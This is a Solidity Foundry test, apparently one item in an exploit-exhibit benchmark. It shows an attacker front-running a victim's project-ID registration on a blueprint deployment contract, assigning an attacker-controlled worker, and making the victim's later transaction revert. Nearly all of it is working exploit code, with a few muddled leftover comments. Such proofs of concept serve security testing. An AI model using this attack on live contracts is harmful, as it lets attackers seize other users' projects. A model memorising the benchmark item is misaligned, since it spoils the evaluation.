// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_334_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = makeAddr("victim");
        address attacker = makeAddr("attacker");
        _attacker(attacker);

        bytes32 pid = keccak256("victim-project-id");

        // probe: victim creates a private deployment project (must succeed pre-attack)
        (bool okBefore,) = victimCall(victim, pid);
        _probe("createPrivateProject", address(blueprint), abi.encodeWithSignature(
            "createProjectIDAndPrivateDeploymentRequest(bytes32,string,address,string)",
            pid, "cfg", workerAddress, "https://app.crestal.network"));
        assertTrue(okBefore, "probe before failed");

        // reset: owner resets nothing needed; use a fresh project state via upgradeProject? projects mapping persists.
        // Instead simulate fresh victim project with a second projectId for the post probe.

        // attacker front-runs victim's second project creation with same projectId,
        // registering it to attacker with attacker-controlled worker
        vm.startPrank(attacker);
        bytes32 reqId = blueprint.createProjectIDAndPrivateDeploymentRequest(
            pid2, "attacker-proposal", attacker, "https://evil.example");
        vm.stopPrank();

        // attacker now controls worker assignment: accept deployment as attacker-worker
        vm.prank(attacker);
        blueprint.submitProofOfDeployment(pid2, reqId, "attacker-proof");

        // victim's fresh transaction with same projectId now reverts (hijacked)
        (bool okAfter,) = victimCall(victim, pid2);
        _probe("createPrivateProject", address(blueprint), abi.encodeWithSignature(
            "createProjectIDAndPrivateDeploymentRequest(bytes32,string,address,string)",
            pid2, "cfg", workerAddress, "https://app.crestal.network"));
        assertFalse(okAfter, "victim call should have failed");
    }

    bytes32 pid2 = keccak256("victim-project-id-2");

    function victimCall(address victim, bytes32 pid) internal returns (bool ok, bytes memory) {
        vm.prank(victim);
        (ok,) = address(blueprint).call(abi.encodeWithSignature(
            "createProjectIDAndPrivateDeploymentRequest(bytes32,string,address,string)",
            pid, "cfg", workerAddress, "https://app.crestal.network"));
        return (ok, "");
    }
}
